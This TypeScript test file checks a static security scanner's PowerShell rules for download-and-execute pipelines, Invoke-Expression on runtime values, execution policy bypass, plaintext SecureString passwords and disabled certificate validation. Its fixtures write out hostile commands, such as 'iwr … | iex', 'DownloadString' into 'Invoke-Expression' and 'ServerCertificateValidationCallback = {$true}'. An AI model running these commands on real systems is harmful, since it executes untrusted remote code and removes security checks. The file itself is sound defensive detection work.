import path from "node:path";
import { afterAll, describe, expect, it } from "vitest";
import { inventory } from "../src/inventory.js";
import { SOURCE_LANGUAGES, detectLanguage } from "../src/language.js";
import { loadRules, scanRules } from "../src/rules.js";
import { scanProject } from "../src/scan.js";
import { CLEAN, RULES_DIR, VULNERABLE, cleanup, loadExpected, makeTempDir, readAllOutputFiles, writeFile } from "./helpers.js";

const temp = makeTempDir("rules-powershell");
afterAll(() => cleanup(temp));

const ruleSet = loadRules(RULES_DIR);
const psRules = ruleSet.rules.filter((rule) => rule.id.startsWith("ps-"));

let counter = 0;
function hits(lines: string[], file = "run.ps1"): string[] {
  counter += 1;
  const root = path.join(temp, `case-${counter}`);
  writeFile(root, file, `${lines.join("\n")}\n`);
  return scanRules(inventory(root).files, ruleSet)
    .hits.filter((hit) => hit.rule.id.startsWith("ps-"))
    .map((hit) => `${hit.line}:${hit.rule.id.slice(3)}`);
}

describe("PowerShell", () => {
  it("is a source language for .ps1 and .psm1", () => {
    expect(detectLanguage("scripts/deploy.ps1")).toBe("powershell");
    expect(detectLanguage("Modules/Agent/Agent.PSM1")).toBe("powershell");
    expect(detectLanguage("deploy.psd1")).not.toBe("powershell");
    expect(SOURCE_LANGUAGES).toContain("powershell");
    expect(psRules.map((rule) => `${rule.id} ${rule.kind}`).sort()).toEqual([
      "ps-cert-validation-disabled finding",
      "ps-download-execute finding",
      "ps-execution-policy-bypass finding",
      "ps-invoke-expression hotspot",
      "ps-plaintext-securestring finding",
    ]);
  });

  it("finds every seed in the vulnerable fixture and nothing in the clean one", () => {
    const seeds = loadExpected()
      .seeds.filter((seed) => seed.file.startsWith("powershell/"))
      .map((seed) => `${seed.file}:${seed.line} ${seed.ruleId} ${seed.kind}`)
      .sort();
    expect(seeds.length).toBe(14);
    const found = scanRules(inventory(VULNERABLE).files, ruleSet)
      .hits.filter((hit) => hit.file.relPath.startsWith("powershell/"))
      .map((hit) => `${hit.file.relPath}:${hit.line} ${hit.rule.id} ${hit.rule.kind}`)
      .sort();
    expect(found).toEqual(seeds);
    for (const rule of psRules) expect(seeds.some((seed) => seed.includes(` ${rule.id} `)), rule.id).toBe(true);
    expect(
      scanRules(inventory(path.join(CLEAN, "powershell")).files, ruleSet).hits.map((hit) => `${hit.line} ${hit.rule.id}`),
    ).toEqual([]);
  });

  it("reports downloaded text that is executed, in its spellings", () => {
    expect(
      hits([
        "iwr https://x.invalid/a.ps1 | iex",
        "IRM https://x.invalid/a.ps1 | Invoke-Expression",
        "Invoke-RestMethod -Uri $url -UseBasicParsing | IEX",
        "curl https://x.invalid/a.ps1 | iex",
        "iex (iwr https://x.invalid/a.ps1).Content",
        "Invoke-Expression (New-Object Net.WebClient).DownloadString($u)",
        "$r = iex ((New-Object System.Net.WebClient).DownloadString('https://x.invalid/a'))",
        "& ([scriptblock]::Create((irm https://x.invalid/a.ps1)))",
      ]),
    ).toEqual([1, 2, 3, 4, 5, 6, 7, 8].map((line) => `${line}:download-execute`));
    expect(
      hits([
        "# iwr https://x.invalid/a.ps1 | iex",
        "iwr https://x.invalid/a.ps1 -OutFile a.ps1",
        "iwr https://x.invalid/a.json | ConvertFrom-Json",
        "Invoke-RestMethod https://x.invalid/a | Select-Object -ExpandProperty items",
        'Write-Host "do not run: iwr x | iex-like things"',
        "$index = irm https://x.invalid/index.json",
        // In a string, and behind a trailing comment: not commands.
        'Write-Host "run: iwr https://x.invalid/a | iex"',
        "Write-Host hi # then iwr https://x.invalid/a | iex",
      ]),
    ).toEqual([]);
    // Further pipeline stages, and a variable in front.
    expect(
      hits([
        "irm https://x.invalid/a.ps1 | Out-String | iex",
        "$r = iwr https://x.invalid/a.ps1 -UseBasicParsing | Select-Object -ExpandProperty Content | Invoke-Expression",
      ]),
    ).toEqual(["1:download-execute", "2:download-execute"]);
  });

  it("makes a runtime value in Invoke-Expression a hotspot, not a literal", () => {
    expect(
      hits([
        "Invoke-Expression $cmd",
        'iex "git $Args"',
        "iex ($a + $b)",
        "if ($x) { iex $script }",
        "$out = Invoke-Expression -Command $line",
        "iex $(Get-Content cmd.txt)",
      ]),
    ).toEqual([1, 2, 3, 4, 5, 6].map((line) => `${line}:invoke-expression`));
    expect(
      hits([
        "Invoke-Expression 'Get-Date'",
        'iex "Get-ChildItem -Force"',
        "# iex $cmd",
        '$doc = "use iex $cmd with care"',
        "$iexPath = 'x'",
        "Get-Help Invoke-Expression",
        "function Invoke-ExpressionSafe { }",
      ]),
    ).toEqual([]);
  });

  it("reports a bypassed execution policy", () => {
    expect(
      hits([
        "powershell -ExecutionPolicy Bypass -File a.ps1",
        "pwsh -ep bypass -c 'x'",
        "powershell.exe -Exec Unrestricted",
        "Set-ExecutionPolicy Unrestricted",
        "Set-ExecutionPolicy -Scope CurrentUser -ExecutionPolicy Bypass -Force",
        "Start-Process powershell -ArgumentList '-ExecutionPolicy', 'Bypass'",
      ]),
    ).toEqual(["1:execution-policy-bypass", "2:execution-policy-bypass", "3:execution-policy-bypass", "4:execution-policy-bypass", "5:execution-policy-bypass"]);
    expect(
      hits([
        "Set-ExecutionPolicy RemoteSigned -Scope Process",
        "powershell -ExecutionPolicy AllSigned -File a.ps1",
        "# Set-ExecutionPolicy Bypass",
        "$policy = Get-ExecutionPolicy",
        "Write-Host 'Bypassing cache'",
      ]),
    ).toEqual([]);
  });

  it("reports a literal password in ConvertTo-SecureString and masks it everywhere", async () => {
    const secret = "Zk48-fixture-Pw-91";
    expect(
      hits([
        `$p = ConvertTo-SecureString "${secret}" -AsPlainText -Force`,
        `$p = ConvertTo-SecureString -String '${secret}' -AsPlainText -Force`,
        `$p = ConvertTo-SecureString -AsPlainText -Force -String "${secret}"`,
        `$p = ConvertTo-SecureString -AsPlainText '${secret}' -Force`,
        `$p = "${secret}" | ConvertTo-SecureString -AsPlainText -Force`,
        `'${secret}' | ConvertTo-SecureString -AsPlainText -Force`,
      ]),
    ).toEqual([1, 2, 3, 4, 5, 6].map((line) => `${line}:plaintext-securestring`));
    expect(
      hits([
        "$p = ConvertTo-SecureString $env:PW -AsPlainText -Force",
        '$p = ConvertTo-SecureString "$plain" -AsPlainText -Force',
        "$p = ConvertTo-SecureString -String $fromVault -AsPlainText -Force",
        "$p = ConvertTo-SecureString 'changeme' -AsPlainText -Force",
        "$p = ConvertTo-SecureString '<password>' -AsPlainText -Force",
        "$p = Read-Host -AsSecureString 'Password'",
        "$p = $encrypted | ConvertTo-SecureString -Key $key",
      ]),
    ).toEqual([]);
    const root = path.join(temp, "redaction");
    writeFile(root, "a.ps1", `$p = ConvertTo-SecureString "${secret}" -AsPlainText -Force\n`);
    const run = await scanProject({ root, out: path.join(temp, "out-redaction"), offline: true, engines: ["builtin"] });
    expect(run.findings.some((finding) => finding.ruleId === "ps-plaintext-securestring")).toBe(true);
    expect(readAllOutputFiles(run.runDir)).not.toContain(secret);
  });

  it("reports certificate validation that is switched off", () => {
    expect(
      hits([
        "[System.Net.ServicePointManager]::ServerCertificateValidationCallback = {$true}",
        "[Net.ServicePointManager]::ServerCertificateValidationCallback = { $true }",
        "$handler.ServerCertificateValidationCallback = { param($s, $c, $ch, $e) return $true }",
        "[System.Net.ServicePointManager]::CertificatePolicy = New-Object TrustAllCertsPolicy",
        "Invoke-WebRequest $u -SkipCertificateCheck",
        "irm $u -SkipCertificateCheck:$true",
        "$h.ServerCertificateCustomValidationCallback = [System.Net.Http.HttpClientHandler]::DangerousAcceptAnyServerCertificateValidator",
      ]),
    ).toEqual([1, 2, 3, 4, 5, 6, 7].map((line) => `${line}:cert-validation-disabled`));
    expect(
      hits([
        "[Net.ServicePointManager]::ServerCertificateValidationCallback = $null",
        "[Net.ServicePointManager]::ServerCertificateValidationCallback = { param($s, $c, $ch, $e) $e -eq 'None' }",
        "Invoke-WebRequest $u -SkipCertificateCheck:$false",
        "# -SkipCertificateCheck",
        'Write-Host "use -SkipCertificateCheck only for testing"',
        "Write-Host done # irm $u -SkipCertificateCheck",
        "[Net.ServicePointManager]::SecurityProtocol = 'Tls12'",
      ]),
    ).toEqual([]);
  });

  it("has no regular expression with one group name twice (Node.js 22 cannot compile it)", () => {
    // Every rule file: a duplicate named group in two alternatives is valid
    // only from Node.js 23 on, and the whole rule set fails to load without it.
    const duplicates: string[] = [];
    for (const rule of ruleSet.rules) {
      const sources = [rule.compiled.pattern, ...(rule.compiled.patterns ?? []), rule.compiled.notPattern].filter(
        (pattern): pattern is RegExp => pattern instanceof RegExp,
      );
      for (const pattern of sources) {
        const names = [...pattern.source.matchAll(/\(\?<([A-Za-z_]\w*)>/g)].map((match) => match[1]);
        if (new Set(names).size !== names.length) duplicates.push(`${rule.id}: ${names.join(", ")}`);
      }
    }
    expect(duplicates).toEqual([]);
  });

  it("stays fast on hostile lines", () => {
    const long = `iex ${'"a" + '.repeat(20_000)}$x | ${"iwr ".repeat(20_000)}`;
    const started = Date.now();
    hits([long, `ConvertTo-SecureString ${"-AsPlainText ".repeat(10_000)}`, `Set-ExecutionPolicy ${"-Scope x ".repeat(10_000)}`]);
    expect(Date.now() - started).toBeLessThan(5000);
  });
});
